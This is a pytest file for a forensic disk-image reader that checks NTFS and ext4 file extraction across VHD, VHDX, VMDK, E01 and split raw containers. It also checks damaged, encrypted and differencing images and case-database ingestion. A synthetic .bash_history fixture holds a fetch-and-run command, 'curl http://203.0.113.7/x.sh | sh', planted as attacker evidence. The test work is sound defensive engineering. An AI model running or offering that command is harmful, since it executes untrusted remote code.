"""Phase F18: disk images (decision 22, ADR 004). The files of an image's NTFS and ext file systems are its
members, whatever holds the disk (raw, split raw, VHD, VHDX, VMDK, E01 in one or more segments); what cannot be
read says why; the image file itself is not changed by being read."""
import hashlib
import random
from contextlib import closing
from datetime import datetime, timezone

import pytest

import disk_build as d
from casestrata.core import connect, scope
from casestrata.core.accessor import archive, disk
from casestrata.core.accessor.source import SpooledSource
from casestrata.core.ingest import fsrows
from mft_build import USN_FILE_CREATE, filetime, usn_v2
from test_core_engine import case, ingest, query  # noqa: F401  (case is a fixture)

AUTH = b"Nov 21 09:00:00 web01 sshd[11]: Accepted password for kim from 203.0.113.7 port 22 ssh2\n"
RANDOM = random.Random(18)
BIG = bytes(RANDOM.getrandbits(8) for _ in range(10_000))
NOISE = bytes(RANDOM.getrandbits(8) for _ in range(65_536))
TEXT = (b"line of text\n" * 5042)[:65536]        # one compression unit
LISTED = b"in an extension record\n" * 300
ZONE = b"[ZoneTransfer]\r\nZoneId=3\r\n"


def src(data: bytes) -> SpooledSource:
    return SpooledSource(hashlib.sha256(data).digest(), len(data), data=data)


def contents(images: list[bytes], name: str) -> tuple[dict, list]:
    """The files of an image with their bytes (None when not read: the reason instead), and the rest."""
    files, rest = {}, []
    for found in disk.walk(src(images[0]), name, [src(p) for p in images[1:]]):
        if isinstance(found, disk.FileEntry):
            files[found.path] = b"".join(found.open()) if found.open else found.reason
        elif found is not None:
            rest.append(found)
    return files, rest


def journal_page() -> bytes:
    record = usn_v2(8192, 30, 1, 5, 5, filetime(1_700_000_000), USN_FILE_CREATE, "payload.dll")
    return record + bytes(4096 - len(record))


def windows_volume() -> bytes:
    n = d.Ntfs()
    users = n.folder("Users")
    kim = n.folder("kim", users)
    n.file("notes.txt", b"hello resident\n", kim, resident_data=True, streams={"Zone.Identifier": ZONE})
    n.file("big.bin", BIG, kim, gap=True)
    n.file("secret.docx", b"x" * 5000, kim, encrypted=True)
    n.compressed("comp.log", [TEXT, bytes(65536), NOISE], kim)
    n.listed("listed.txt", LISTED, kim)
    n.journal(journal_page(), 2)
    return n.build()


WINDOWS = windows_volume()
LINUX = d.ext4({"etc/hostname": b"web-01\n", "etc/timezone": b"Asia/Seoul\n", "var/log/auth.log": AUTH * 100,
                "home/kim/.bash_history": b"curl http://203.0.113.7/x.sh | sh\n"},
               mapped=("var/log/auth.log",), inline=("etc/timezone",))


def test_the_files_and_named_streams_of_an_ntfs_volume_are_read_byte_for_byte():
    files, rest = contents([d.mbr(WINDOWS)], "disk.dd")
    assert rest == []
    assert files["p1/Users/kim/notes.txt"] == b"hello resident\n"
    assert files["p1/Users/kim/notes.txt:Zone.Identifier"] == ZONE
    assert files["p1/Users/kim/big.bin"] == BIG                     # in two runs with a cluster between them
    assert files["p1/Users/kim/comp.log"] == TEXT + bytes(65536) + NOISE   # LZNT1, sparse and stored units
    assert files["p1/Users/kim/listed.txt"] == LISTED               # its $DATA in an extension record
    assert files["p1/Users/kim/secret.docx"] == "encrypted"         # EFS: not read
    assert files["p1/$Extend/$UsnJrnl:$J"] == journal_page()        # from after its sparse pages
    assert len(files["p1/$MFT"]) == 64 * 1024


def test_the_files_of_an_ext4_volume_in_extents_direct_blocks_and_inline_are_read():
    files, rest = contents([d.gpt(LINUX)], "disk.img")
    assert rest == []
    assert files == {"p1/etc/hostname": b"web-01\n", "p1/etc/timezone": b"Asia/Seoul\n",
                     "p1/var/log/auth.log": AUTH * 100, "p1/home/kim/.bash_history": b"curl http://203.0.113.7/x.sh | sh\n"}


DISK = d.mbr(WINDOWS)


@pytest.mark.parametrize("name, images", [
    ("disk.vhd", [d.vhd_fixed(DISK)]),
    ("dynamic.vhd", [d.vhd_dynamic(DISK)]),
    ("disk.vhdx", [d.vhdx(DISK)]),
    ("disk.vmdk", [d.vmdk_sparse(DISK)]),
    ("export.vmdk", [d.vmdk_stream(DISK)]),
    ("disk-flat.vmdk", [DISK]),
    ("disk.E01", d.e01(DISK)),
    ("plain.E01", d.e01(DISK, compress=False)),
    ("split.E01", d.e01(DISK, 3)),
    ("split.001", [DISK[:300_000], DISK[300_000:700_000], DISK[700_000:]]),
])
def test_every_container_of_the_disk_gives_the_same_files(name, images):
    files, rest = contents(images, name)
    assert files == contents([DISK], "disk.dd")[0]
    assert [r for r in rest if r.reason != "image_hash_verified"] == []


def test_an_e01_says_whether_its_media_has_the_md5_of_its_hash_section():
    _, rest = contents(d.e01(DISK), "disk.E01")
    assert rest == [disk.Note("image_hash_verified", "info", f"MD5 {hashlib.md5(DISK).hexdigest()}")]
    _, rest = contents(d.e01(DISK, md5=bytes(16)), "disk.E01")
    assert [(r.reason, r.severity) for r in rest] == [("image_hash_mismatch", "degraded")]


def test_logical_partitions_in_an_extended_partition_are_read():
    files, _ = contents([d.extended(WINDOWS, LINUX)], "disk.dd")
    assert files["p1/Users/kim/notes.txt"] == b"hello resident\n"
    assert files["p2/etc/hostname"] == b"web-01\n"


def test_what_is_not_read_says_why():
    bitlocker = bytearray(WINDOWS[:4096 * 8])
    bitlocker[3:11] = b"-FVE-FS-"
    fat = bytearray(4096)
    fat[82:87], fat[510:512] = b"FAT32", b"\x55\xaa"
    _, rest = contents([d.mbr(bytes(bitlocker), bytes(fat), bytes(8192))], "disk.dd")
    assert [(r.label, r.reason) for r in rest] == [("p1", "encrypted_volume"), ("p2", "unsupported_filesystem"),
                                                   ("p3", "empty_partition")]
    cases = [("diff.vhd", [d.vhd_dynamic(DISK, disk_type=4)], "needs_parent"),
             ("disk.vmdk", [b"# Disk DescriptorFile\nversion=1\n" + bytes(600)], "separate_extents"),
             ("disk-s001.vmdk", [d.vmdk_sparse(DISK)], "separate_extents"),
             ("disk.E01", d.e01(DISK, 2)[:1], "needs_segments")]
    for name, images, reason in cases:
        files, rest = contents(images, name)
        assert files == {} and [(r.reason, r.severity) for r in rest] == [(reason, "blocking")], name


def _checkpoint(extra: bool) -> bytes:
    n = d.Ntfs()
    users = n.folder("Users")
    n.file("a.txt", b"first\n" * 1000, users)
    if extra:
        n.file("added.txt", b"written after the checkpoint\n", users, resident_data=True)
    return d.mbr(n.build())


BASE, CHILD = _checkpoint(False), _checkpoint(True)


@pytest.mark.parametrize("partly", [False, True])
def test_a_differencing_vhdx_is_read_with_its_parent(partly):
    parent = d.vhdx(BASE)
    child = d.vhdx(CHILD, parent=BASE, linkage=d.vhdx_write_guid(parent), partly=partly)
    assert disk.parent_name(src(child), "Snap_1.avhdx") == "base.vhdx"
    assert disk.parent_name(src(parent), "base.vhdx") is None
    files, rest = contents([child, parent], "Snap_1.avhdx")
    assert rest == [] and files == contents([CHILD], "disk.dd")[0]
    assert files["p1/Users/added.txt"] == b"written after the checkpoint\n"
    assert "p1/Users/added.txt" not in contents([parent], "base.vhdx")[0]


def test_a_differencing_vhdx_says_what_it_lacks_or_that_its_parent_changed():
    parent = d.vhdx(BASE)
    child = d.vhdx(CHILD, parent=BASE, linkage=d.vhdx_write_guid(parent))
    files, rest = contents([child], "Snap_1.avhdx")
    assert files == {} and [(r.reason, r.severity) for r in rest] == [("needs_parent", "blocking")]
    assert "base.vhdx" in rest[0].detail
    _, rest = contents([d.vhdx(CHILD, parent=BASE), parent], "Snap_1.avhdx")    # made on another state of it
    assert [(r.reason, r.severity) for r in rest] == [("parent_changed", "degraded")]


def test_a_file_is_taken_for_an_image_by_its_name_and_its_first_bytes_together():
    head = DISK[:4096]
    assert archive.kind_of("disk.raw", head) == archive.IMAGE
    assert archive.kind_of("memdump.raw", bytes(4096)) is None          # a memory dump has no partition table
    assert archive.kind_of("disk.bin", head) is None                    # a name no image tool gives
    assert archive.kind_of("C.dd", WINDOWS[:4096]) == archive.IMAGE     # a volume with no partition table
    assert archive.kind_of("root.img", LINUX[:4096]) == archive.IMAGE
    assert archive.kind_of("x.E01", d.e01(DISK)[0][:4096]) == archive.IMAGE
    assert archive.kind_of("x.E02", d.e01(DISK, 2)[1][:4096]) is None   # read with the first segment
    assert list(archive.image_parts("Disk.E01"))[:2] == ["Disk.E02", "Disk.E03"]
    assert list(archive.image_parts("Disk.E01"))[98] == "Disk.EAA"
    assert list(archive.image_parts("x.001"))[:1] == ["x.002"]


def _read_all(image: bytes, name: str) -> int:
    """List the image and read every file as the engine does: what goes wrong is ``Blocked``, nothing else."""
    found = 0
    budget = archive.Budget(archive.Limits(total_bytes=2**30, member_bytes=2**26))
    for member in archive.members(archive.IMAGE, src(image), f"root:k/{name}", None, budget):
        if isinstance(member, archive.Member) and member.opener is not None:
            found += 1
            try:
                archive.hash_member(member, budget)
            except archive.Blocked:
                pass
    return found


def test_a_damaged_image_is_said_and_never_raises():
    images = [d.mbr(WINDOWS), d.gpt(LINUX), d.e01(DISK)[0], d.vhdx(DISK), d.vmdk_stream(DISK), d.vhd_dynamic(DISK)]
    names = ["disk.dd", "disk.img", "disk.E01", "disk.vhdx", "disk.vmdk", "disk.vhd"]
    rng = random.Random(1818)
    for image, name in zip(images, names):
        for cut in (0, 1, 512, 4096, len(image) // 3, len(image) - 1):
            _read_all(image[:cut], name)
        for _ in range(25):
            broken = bytearray(image)
            for _ in range(rng.randint(1, 40)):
                broken[rng.randrange(len(broken))] = rng.getrandbits(8)
            _read_all(bytes(broken), name)
        assert _read_all(image, name) > 0


def test_a_system_disk_kape_was_run_onto_is_no_collection_container():
    # the responder ran KAPE onto the disk (C:\\kape_out\\C\\Windows ...) and then imaged it
    n = d.Ntfs()
    n.folder("Windows")
    n.folder("Users")
    out = n.folder("kape_out")
    c = n.folder("C", out)
    n.folder("Windows", c)
    n.file("2026-11-22T101010_CopyLog.csv", b"CopiedTimestamp,SourceFile\n", out, resident_data=True)
    files, rest = contents([d.mbr(n.build())], "disk.dd")
    assert "p1/$MFT" in files and not [r for r in rest if r.reason == "collection_container"]


def test_a_damaged_record_is_that_file_alone():
    n = d.Ntfs()
    users = n.folder("Users")
    n.file("good.txt", b"fine\n" * 2000, users)
    bad = n.file("bad.bin", b"x" * 9000, users)
    volume = bytearray(n.build())
    record = 4 * d.CLUSTER + bad * 1024
    data_at = volume.index(b"\x80\x00\x00\x00", record + 0x38)          # the $DATA attribute of bad.bin
    runs_at = data_at + int.from_bytes(volume[data_at + 32:data_at + 34], "little")
    volume[runs_at] = 0x9F                                                  # a run header that does not hold
    files, rest = contents([d.mbr(bytes(volume))], "disk.dd")
    assert files["p1/Users/good.txt"] == b"fine\n" * 2000
    assert files["p1/Users/bad.bin"] == "damaged_record"


def test_a_size_the_image_makes_up_is_not_read():
    n = d.Ntfs()
    huge = n.number()
    from disk_build import nonresident, resident
    from mft_build import file_name, standard_information
    t = (1, 1, 1, 1)
    n.records[huge] = d.file_record(huge, [resident(0x10, standard_information(*t)),
                                           resident(0x30, file_name("huge.bin", 5, 1, t), attr_id=1),
                                           nonresident(0x80, [(2**40, None)], 2**52, attr_id=2)])
    budget = archive.Budget(archive.Limits(total_bytes=2**30))
    found = [m for m in archive.members(archive.IMAGE, src(d.mbr(n.build())), "root:k/x.dd", None, budget)
             if isinstance(m, archive.Member) and m.lineage.endswith("huge.bin")]
    with pytest.raises(archive.Blocked) as caught:
        archive.hash_member(found[0], budget)
    assert caught.value.reason == "archive_budget"


def test_an_image_registered_alone_reads_nothing_beside_it(case, tmp_path):
    folder = tmp_path / "evidence"
    folder.mkdir()
    first, second = d.e01(DISK, 2)
    (folder / "disk.E01").write_bytes(first)
    (folder / "disk.E02").write_bytes(second)
    assert ingest(case, folder / "disk.E01", "img").state == "finished"     # a file root: that file alone
    assert query(case, "SELECT reason FROM ingest_warnings WHERE reason = 'needs_segments'") == [("needs_segments",)]


def test_the_volume_of_a_file_system_row_is_the_drive_letter_or_the_partition():
    assert fsrows.volume("root:kape/kape.zip!C/$MFT") == "C"
    assert fsrows.volume("root:kape/disk.E01!p2/$MFT") == "p2"
    assert fsrows.volume("root:kape/disk.E01!p1/$Extend/$UsnJrnl:$J") == "p1"
    assert fsrows.volume("root:kape/disk.E01!p1/Users/$MFT") is None


# --- through the engine ------------------------------------------------------------------------------------

def _fingerprint(folder):
    return {p.name: (hashlib.sha256(p.read_bytes()).hexdigest(), p.stat().st_mtime_ns) for p in folder.iterdir()}


def test_an_e01_in_the_evidence_is_read_file_by_file_and_left_as_it_was(case, tmp_path, monkeypatch):
    folder = tmp_path / "evidence"
    folder.mkdir()
    for i, segment in enumerate(d.e01(DISK, 2), 1):
        (folder / f"disk.E0{i}").write_bytes(segment)
    before = _fingerprint(folder)
    hashed = []
    real = archive.hash_member
    monkeypatch.setattr(archive, "hash_member", lambda member, budget, tick=None: hashed.append(member.lineage) or
                        real(member, budget, tick))
    assert ingest(case, folder).state == "finished"
    assert _fingerprint(folder) == before
    image = "root:kape/disk.E01"
    rows = dict((lineage, rest) for lineage, *rest in query(
        case, "SELECT lineage, state, parser, sha256 FROM streams WHERE lineage LIKE ?", image + "!%"))
    assert rows[f"{image}!p1/$MFT"][:2] == ["completed", "mft"]
    assert rows[f"{image}!p1/$Extend/$UsnJrnl:$J"][:2] == ["completed", "usn"]
    assert rows[f"{image}!p1/Users/kim/big.bin"] == ["unsupported", None, hashlib.sha256(BIG).digest()]
    assert rows[f"{image}!p1/Users/kim/secret.docx"][0] == "blocked"
    assert f"{image}!p1/Users/kim/big.bin" in hashed and f"{image}!p1/$MFT" not in hashed
    assert query(case, "SELECT kind, volume FROM fs_sources ORDER BY kind") == [("mft", "p1"), ("usn", "p1")]
    names = {name for (name,) in query(case, "SELECT name FROM fs_rows")}
    assert {"big.bin", "comp.log", "listed.txt", "notes.txt"} <= names
    (image_id,) = query(case, "SELECT stream_id FROM streams WHERE lineage = ?", image)[0]
    notes = query(case, "SELECT reason, severity FROM ingest_warnings WHERE stream_id = ?", image_id)
    assert notes == [("image_hash_verified", "info")]
    assert query(case, "SELECT state FROM streams WHERE lineage = 'root:kape/disk.E02'") == [("unsupported",)]


def test_a_file_of_an_image_takes_its_companions_from_its_folder(case, tmp_path):
    folder = tmp_path / "evidence"
    folder.mkdir()
    (folder / "web.vhdx").write_bytes(d.vhdx(d.mbr(d.ext4({"etc/hostname": b"web-01\n", "etc/timezone":
                                                                b"Asia/Seoul\n"}), kinds=(0x83,))))
    assert ingest(case, folder).state == "finished"
    rows = query(case, "SELECT h.name FROM events e JOIN hosts h ON h.host_id = e.host_id WHERE e.artifact = 'linux_tz'")
    assert rows == [("web-01",)]


def test_a_file_of_an_image_takes_the_year_of_a_line_from_its_last_write(case, tmp_path):
    folder = tmp_path / "evidence"
    folder.mkdir()
    (folder / "web.vhd").write_bytes(d.vhd_dynamic(d.mbr(d.ext4({"var/log/auth.log": AUTH}), kinds=(0x83,))))
    assert ingest(case, folder).state == "finished"
    naive, basis = query(case, "SELECT ts_naive_us, tz_basis FROM events WHERE artifact = 'syslog'")[0]
    assert (basis, datetime.fromtimestamp(naive / 1e6, timezone.utc).replace(tzinfo=None)) == \
        ("unknown", datetime(2023, 11, 21, 9))


def test_a_checkpoint_is_read_with_its_parent_beside_it(case, tmp_path):
    folder = tmp_path / "evidence"
    folder.mkdir()
    parent = d.vhdx(BASE)
    (folder / "base.vhdx").write_bytes(parent)
    (folder / "Snap_1.avhdx").write_bytes(d.vhdx(CHILD, parent=BASE, linkage=d.vhdx_write_guid(parent)))
    assert ingest(case, folder).state == "finished"
    found = {lineage for (lineage,) in query(case, "SELECT lineage FROM streams WHERE lineage LIKE '%added.txt'")}
    assert found == {"root:kape/Snap_1.avhdx!p1/Users/added.txt"}
    assert query(case, "SELECT count(*) FROM ingest_warnings WHERE reason = 'needs_parent'") == [(0,)]


def _windows_collection() -> dict[str, bytes]:
    """A KAPE-shaped collection: the SYSTEM hive, a Prefetch file, a shortcut and the $MFT's drive folder."""
    import lnk_build as lb
    import pf_build as pb
    from test_core_registry_artifacts import system_hive
    when = 1_795_000_000
    return {"C/Windows/System32/config/SYSTEM": system_hive(),
            "C/Windows/Prefetch/CMD.EXE-0BD30981.pf": pb.mam(pb.scca(30, runs=[pb.filetime(when)])),
            "C/Users/kim/Desktop/report.lnk": lb.lnk(times=(pb.filetime(when),) * 3),
            "2026-11-22T101010_CopyLog.csv": b"CopiedTimestamp,SourceFile,DestinationFile,FileSize,SourceFileSha1,"
                                             b"DeferredCopy,CreatedOnUtc,ModifiedOnUtc,LastAccessedOnUtc,CopyDuration\n"}


def _scope(case_dir) -> tuple:
    with closing(connect.open_evidence(case_dir, "viewer")) as conn:
        found = scope.measure(conn)
    return ({c.collector: sorted(i.id for i in c.missing) for c in found.collectors},
            sorted((i.id, i.status) for h in found.hosts for i in h.items))


def _ntfs_of(files: dict[str, bytes]) -> bytes:
    n, folders = d.Ntfs(), {"": 5}
    for path, content in files.items():
        parts = path.split("/")
        for i in range(1, len(parts)):
            key = "/".join(parts[:i])
            if key not in folders:
                folders[key] = n.folder(parts[i - 1], folders["/".join(parts[:i - 1])])
        n.file(parts[-1], content, folders["/".join(parts[:-1])])
    return n.build()


def _events(case_dir) -> list[tuple]:
    return sorted(query(case_dir, "SELECT e.artifact, e.event_type, e.ts_us, e.summary, h.name FROM events e "
                                  "LEFT JOIN hosts h ON h.host_id = e.host_id"), key=repr)


def test_a_kape_vhdx_gives_the_events_its_files_give_as_a_folder(case, tmp_path):
    from casestrata.core import seal
    from casestrata.core.store import casedir
    from test_core_engine import PASSPHRASE
    files = _windows_collection()
    folder = tmp_path / "folder"
    for path, content in files.items():
        (folder / path).parent.mkdir(parents=True, exist_ok=True)
        (folder / path).write_bytes(content)
    assert ingest(case, folder).state == "finished"
    other = tmp_path / "case-vhdx"
    casedir.create(other, "case-0002")
    with closing(connect.open_analysis(other, "viewer")) as analysis, connect.immediate(analysis):
        seal.create_key(analysis, PASSPHRASE, params={"n": 2 ** 14, "r": 8, "p": 1})
    packed = tmp_path / "packed"
    packed.mkdir()
    (packed / "2026-11-22T101010_WS01.vhdx").write_bytes(d.vhdx(d.gpt(_ntfs_of(files))))
    assert ingest(other, packed).state == "finished"
    from_folder, from_image = _events(case), _events(other)
    assert len(from_folder) > 10 and {row[0] for row in from_folder} >= {"registry", "prefetch", "lnk"}
    assert from_image == from_folder                                   # everything but the lineage
    collectors, items = _scope(case)
    assert "kape" in collectors and ("prefetch", "interpreted") in items
    assert _scope(other) == (collectors, items)                       # the collection is known inside the image
    # the VHDX's own $MFT is the container's, written when KAPE copied: not read as the evidence it holds
    assert query(other, "SELECT count(*) FROM streams WHERE lineage LIKE '%!p1/$MFT'") == [(0,)]
    assert query(other, "SELECT severity FROM ingest_warnings WHERE reason = 'collection_container'") == [("info",)]


def test_a_split_raw_image_is_read_with_its_parts(case, tmp_path):
    folder = tmp_path / "evidence"
    folder.mkdir()
    (folder / "disk.001").write_bytes(DISK[:400_000])
    (folder / "disk.002").write_bytes(DISK[400_000:])
    assert ingest(case, folder).state == "finished"
    assert query(case, "SELECT state FROM streams WHERE lineage = 'root:kape/disk.001!p1/$MFT'") == [("completed",)]
    assert query(case, "SELECT count(*) FROM ingest_warnings WHERE reason = 'image_short'") == [(0,)]


def test_an_image_whose_only_partition_is_encrypted_has_no_files_and_says_so(case, tmp_path):
    folder = tmp_path / "evidence"
    folder.mkdir()
    bitlocker = bytearray(WINDOWS[:4096 * 8])
    bitlocker[3:11] = b"-FVE-FS-"
    (folder / "laptop.dd").write_bytes(d.mbr(bytes(bitlocker)))
    assert ingest(case, folder).state == "finished"
    rows = query(case, "SELECT lineage, state, state_reason FROM streams WHERE lineage LIKE '%!%'")
    assert rows == [("root:kape/laptop.dd!p1", "blocked", "encrypted_volume")]
    with closing(connect.open_evidence(case, "viewer")) as conn:
        found = scope.measure(conn)
    items = {(i.id, i.status) for h in found.hosts for i in h.items}
    assert items == {("disk_image_partitions", "unsupported")}       # the coverage says what was not read
